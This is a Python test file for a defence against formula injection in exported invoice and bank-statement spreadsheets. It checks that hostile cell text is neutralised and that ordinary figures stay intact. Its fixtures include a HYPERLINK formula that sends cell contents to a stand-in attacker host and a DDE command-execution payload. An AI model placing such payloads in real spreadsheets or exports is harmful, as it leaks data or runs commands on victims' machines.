"""Formula injection in exported spreadsheets. (P5.1)

The text in an export is not ours. Supplier names, line descriptions and
invoice numbers come out of documents anybody can upload - and, since the
inbox shipped, documents anybody on an allow-list can email in. A cell that
begins with `=`, `+`, `-` or `@` is read by Excel as a formula, and a formula
can send the sheet's contents to a URL or lie about a total.

The existing CSV and XLSX exports wrote that text verbatim, and openpyxl turns
any string starting with `=` into a live formula cell. These tests pin the fix
down with real round trips - writing a hostile file, reopening it and looking
at the cell type and the raw XML - rather than trusting a reading of how a
library behaves.

Equally important is what must NOT change. A negative amount held as the text
`-12.50` is not an attack, and prefixing it would corrupt every figure in the
file, so a good half of this file is about leaving ordinary data alone.
"""
import io
import zipfile
from decimal import Decimal

import pytest
from openpyxl import load_workbook

import csv_util
import export_safety
import xlsx_util

HOSTILE = {
    "vendor": {"name": '=HYPERLINK("http://evil.example/?x="&A1,"click")',
               "email": "@SUM(1+1)", "address": "+1+1", "phone": "-2+3"},
    "invoice_number": "=1+1",
    "currency": "NGN",
    "line_items": [{"description": "=cmd|' /C calc'!A0", "quantity": 1,
                    "unit_price": "1.00", "amount": "1.00"}],
    "total": "1.00",
}


# ─── What counts as dangerous ────────────────────────────────────────────────
@pytest.mark.parametrize("value", [
    "=1+1", "+1+1", "-2+3", "@SUM(A1)", "\t=1", "\r=1",
    '=HYPERLINK("http://evil.example")', "=cmd|' /C calc'!A0",
    " =1+1",          # leading space: some importers skip it
    "+234 803 123 4567",   # a phone number IS a formula to a spreadsheet
    "-Transfer to savings",
])
def test_these_are_read_as_formulas_and_are_defused(value):
    assert export_safety.is_dangerous(value)
    assert export_safety.csv_cell(value) == "'" + value


@pytest.mark.parametrize("value", [
    "-12.50", "+12.50", "-1,234,567.89", "1234.56", "0", "-0.5", "+.5", "-1e5",
    "Acme Supplies Ltd", "INV-2026-001", "", "N/A", "12-Nov-2026", "  plain text",
])
def test_ordinary_text_and_plain_numbers_are_left_alone(value):
    """Prefixing `-12.50` would corrupt every negative figure in the file."""
    assert not export_safety.is_dangerous(value)
    assert export_safety.csv_cell(value) == value


def test_things_that_are_not_text_pass_straight_through():
    for value in (Decimal("-12.50"), 12, -3.5, None, True):
        assert export_safety.csv_cell(value) is value


def test_a_signed_expression_is_not_mistaken_for_a_number():
    """The number check is strict on purpose: `-2+3` and `+1+1` are formulas
    that merely start the way a number does."""
    for value in ("-2+3", "+1+1", "-1-1", "+5*5", "-1,2,3x"):
        assert export_safety.is_dangerous(value), value


def test_a_row_of_mixed_values_is_defused_cell_by_cell():
    row = export_safety.csv_row(["=1+1", "ok", None, Decimal("-4.00"), "-4.00", "@x"])
    assert row == ["'=1+1", "ok", "", Decimal("-4.00"), "-4.00", "'@x"]


# ─── The existing exporters ──────────────────────────────────────────────────
def test_the_existing_csv_export_no_longer_carries_a_live_formula():
    import csv

    text = csv_util.invoice_to_csv(HOSTILE)
    for cell in next(csv.reader(io.StringIO(text.split("\r\n", 1)[1]))):
        assert not export_safety.is_dangerous(cell), cell


def test_the_existing_csv_export_still_keeps_ordinary_figures_intact():
    import csv

    plain = {"vendor": {"name": "Acme Ltd"}, "invoice_number": "INV-1",
             "currency": "NGN", "total": "-12.50", "discount": "-5.00",
             "line_items": [{"description": "Widget", "quantity": 1,
                             "unit_price": "-12.50", "amount": "-12.50"}]}
    cells = next(csv.reader(io.StringIO(csv_util.invoice_to_csv(plain).split("\r\n", 1)[1])))
    assert "-12.50" in cells
    assert not any(c.startswith("'") for c in cells)


def test_the_existing_xlsx_export_stores_hostile_text_as_a_string_not_a_formula():
    """A real round trip: write it, reopen it, and look at the raw XML."""
    blob = xlsx_util.document_to_xlsx("invoice", HOSTILE)

    sheet = load_workbook(io.BytesIO(blob)).active
    hostile_cells = [
        cell for row in sheet.iter_rows(min_row=2) for cell in row
        if isinstance(cell.value, str) and cell.value[:1] in "=+-@"
    ]
    assert hostile_cells, "the fixture should have produced some"
    for cell in hostile_cells:
        assert cell.data_type == "s", (cell.coordinate, cell.value)

    raw = zipfile.ZipFile(io.BytesIO(blob)).read("xl/worksheets/sheet1.xml").decode()
    assert "<f>" not in raw, "a formula element made it into the sheet"


def test_the_xlsx_keeps_the_original_text_rather_than_quoting_it():
    """There is no visible quote to show in a typed cell, so the characters
    survive exactly as extracted."""
    sheet = load_workbook(
        io.BytesIO(xlsx_util.document_to_xlsx("invoice", HOSTILE))
    ).active
    assert str(sheet.cell(row=2, column=1).value).startswith("=HYPERLINK(")


def test_the_xlsx_still_writes_numbers_as_numbers():
    sheet = load_workbook(io.BytesIO(xlsx_util.document_to_xlsx("invoice", {
        "vendor": {"name": "Acme"}, "invoice_number": "1", "currency": "NGN",
        "line_items": [{"description": "x", "quantity": 2, "unit_price": 3.5,
                        "amount": 7.0}],
        "total": 7.0,
    }))).active
    numeric = [c.value for row in sheet.iter_rows(min_row=2) for c in row
               if isinstance(c.value, int | float)]
    assert 7.0 in numeric or 7 in numeric


def test_a_hostile_statement_description_is_defused_in_both_formats():
    """Bank statements are the nastiest input: the description column is free
    text written by a stranger who had the right to send you money."""
    statement = {
        "bank_name": "A Bank", "account_number": "123", "period_start": "2026-10-01",
        "period_end": "2026-10-31", "currency": "NGN",
        "transactions": [{"date": "2026-10-02", "description": '=HYPERLINK("http://x")',
                          "debit": "10.00", "credit": None, "balance": "90.00",
                          "reference": "@ref"}],
    }
    csv_text = csv_util.statement_to_csv(statement)
    assert "'=HYPERLINK" in csv_text and "'@ref" in csv_text

    sheet = load_workbook(io.BytesIO(xlsx_util.document_to_xlsx("statement", statement))).active
    types = {c.value: c.data_type for row in sheet.iter_rows(min_row=2) for c in row
             if isinstance(c.value, str) and c.value[:1] in "=@"}
    assert types and set(types.values()) == {"s"}
